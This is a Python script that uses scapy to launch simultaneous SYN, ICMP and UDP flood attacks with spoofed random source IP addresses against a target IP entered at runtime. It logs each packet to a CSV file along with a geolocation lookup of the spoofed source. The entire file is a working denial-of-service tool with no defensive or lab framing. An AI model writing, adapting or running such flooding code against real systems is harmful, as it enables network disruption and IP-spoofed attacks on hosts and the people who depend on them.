import sys
import time
import random
from scapy.layers.inet import TCP, IP, ICMP, UDP
from scapy.sendrecv import send
import csv
import requests  # For web requests to ip-api.com
from datetime import datetime
import os
import threading

# Function to randomly generate IP addresses
def random_ip():
    return ".".join(map(str, (random.randint(0, 255) for _ in range(4))))

# Function to fetch IP location (country) using ip-api.com
def get_ip_location(ip_address):
    try:
        response = requests.get(f"http://ip-api.com/csv/{ip_address}?fields=status,message,country,countryCode,region,regionName,city,zip,lat,lon,timezone,isp,org,as,query", timeout=25)
        data = response.text
        data_list = data.split(",")
        
        # Check if status is "success"
        if data_list[0] == "fail":
            raise Exception(data_list[1])

        return data_list[1]  # Return the country field from the CSV response
    except Exception as e:
        print(f"Error fetching location for IP {ip_address}: {e}")
        return "Unknown"

# Logging the attacks into a CSV file
def log_attack(src_ip, target_ip, attack_type, packet_count, bytes_per_second):
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    country = get_ip_location(src_ip)  # Fetch location of the source IP

    # Specify a full path to the CSV file
    csv_file_path = os.path.join(os.getcwd(), "attack_log.csv")
    try:
        with open(csv_file_path, mode="a", newline="") as file:
            writer = csv.writer(file)
            writer.writerow([src_ip, target_ip, attack_type, timestamp, country, packet_count, bytes_per_second])
        print(f"Logged attack: {src_ip} -> {target_ip} ({attack_type}) with {packet_count} packets and {bytes_per_second} bytes/second") # this will be the header row in the csv file 
    except Exception as e:
        print(f"Error writing to CSV: {e}")

# Launching SYN Flood Attack
def syn_flood(target_ip, attack_duration):
    end_time = time.time() + attack_duration
    packet_count = 0
    total_bytes = 0  # To track total bytes sent
    while time.time() < end_time:
        src_ip = random_ip()  # random source IP
        src_port = random.randint(1024, 65535)
        ip_layer = IP(src=src_ip, dst=target_ip)
        tcp_layer = TCP(sport=src_port, dport=80, flags='S')  # SYN flag set
        packet = ip_layer / tcp_layer
        send(packet, verbose=False)
        packet_count += 1
        total_bytes += len(packet)  # Add the size of the packet
        log_attack(src_ip, target_ip, "SYN Flood", packet_count, 0)  # Log attack without bytes per second

    bytes_per_second = total_bytes / attack_duration if attack_duration > 0 else 0
    log_attack(src_ip, target_ip, "SYN Flood", packet_count, bytes_per_second)  # Log final stats

# Launch ICMP (Ping) Flood Attack
def icmp_flood(target_ip, attack_duration):
    end_time = time.time() + attack_duration
    packet_count = 0
    total_bytes = 0  # To track total bytes sent
    while time.time() < end_time:
        src_ip = random_ip()  # Spoofed source IP
        ip_layer = IP(src=src_ip, dst=target_ip)
        icmp_layer = ICMP()
        packet = ip_layer / icmp_layer
        send(packet, verbose=False)
        packet_count += 1
        total_bytes += len(packet)  # Add the size of the packet
        log_attack(src_ip, target_ip, "ICMP Flood", packet_count, 0)  # Log attack without bytes per second

    bytes_per_second = total_bytes / attack_duration if attack_duration > 0 else 0
    log_attack(src_ip, target_ip, "ICMP Flood", packet_count, bytes_per_second)  # Log final stats

# Launch UDP Flood Attack
def udp_flood(target_ip, attack_duration):
    end_time = time.time() + attack_duration
    packet_count = 0
    total_bytes = 0  # To track total bytes sent
    while time.time() < end_time:
        src_ip = random_ip()  # Spoofed source IP
        src_port = random.randint(1024, 65535)
        dst_port = random.randint(1024, 65535)  # Random destination port
        ip_layer = IP(src=src_ip, dst=target_ip)
        udp_layer = UDP(sport=src_port, dport=dst_port)  # UDP layer
        packet = ip_layer / udp_layer / ("X" * random.randint(10, 1500))  # Add some random payload
        send(packet, verbose=False)
        packet_count += 1
        total_bytes += len(packet)  # Add the size of the packet
        log_attack(src_ip, target_ip, "UDP Flood", packet_count, 0)  # Log attack without bytes per second

    bytes_per_second = total_bytes / attack_duration if attack_duration > 0 else 0
    log_attack(src_ip, target_ip, "UDP Flood", packet_count, bytes_per_second)  # Log final stats

# Function to launch SYN, ICMP, and UDP flood attacks simultaneously
def launch_parallel_attacks(target_ip, attack_duration):
    syn_thread = threading.Thread(target=syn_flood, args=(target_ip, attack_duration))
    icmp_thread = threading.Thread(target=icmp_flood, args=(target_ip, attack_duration))
    udp_thread = threading.Thread(target=udp_flood, args=(target_ip, attack_duration))

    # Start all threads
    syn_thread.start()
    icmp_thread.start()
    udp_thread.start()

    # Wait for all threads to finish
    syn_thread.join()
    icmp_thread.join()
    udp_thread.join()

# Main function
if __name__ == "__main__":
    target_ip = input("Enter the target IP address: ")  # Get target IP from user input
    attack_duration = int(input("Enter attack duration in seconds: "))  # Get attack duration from user input

    # Specify a full path to the CSV file
    csv_file_path = os.path.join(os.getcwd(), "attack_log.csv")
    
    try:
        # Prepare CSV file with headers
        with open(csv_file_path, mode="w", newline="") as file:
            writer = csv.writer(file)
            writer.writerow(["Source IP", "Target IP", "Attack Type", "Timestamp", "Country", "Packet Count", "Bytes per Second"])
        print(f"CSV file created at: {csv_file_path}")
    except Exception as e:
        print(f"Error creating CSV file: {e}")
        print(f"Current working directory: {os.getcwd()}")
        csv_file_path = "C:/path/to/your/directory/attack_log.csv"

    # Launch all attacks simultaneously
    launch_parallel_attacks(target_ip, attack_duration)
